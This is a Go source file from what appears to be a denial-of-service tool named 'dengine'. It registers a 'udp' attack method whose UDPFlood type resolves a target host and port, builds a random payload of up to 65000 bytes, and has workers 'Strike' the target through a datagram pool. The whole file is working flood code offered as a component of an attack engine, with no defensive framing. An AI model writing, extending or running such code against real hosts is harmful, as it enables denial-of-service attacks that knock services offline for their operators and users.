package methods

import (
	"sync"

	"dengine/internal/engine"
	"dengine/internal/netutil"
)

func init() {
	engine.Register("udp", false, func() engine.Attacker { return &UDPFlood{} })
}

// UDPFlood sends random datagrams at the target port.
type UDPFlood struct {
	payload []byte
	pool    *udpPool
	once    sync.Once
}

func (u *UDPFlood) Setup(cfg *engine.Config) error {
	size := clampInt(cfg.IntOpt("size", 1024), 1, 65000)
	u.payload = netutil.RandBytes(size)
	addr, err := resolveUDP(cfg.Target, cfg.Port)
	if err != nil {
		return err
	}
	u.pool = newUDPPool(addr)
	return nil
}

func (u *UDPFlood) Strike(wid int) (int, error) {
	return u.pool.send(wid, u.payload)
}

func (u *UDPFlood) Close() {
	u.once.Do(func() {
		if u.pool != nil {
			u.pool.close()
		}
	})
}
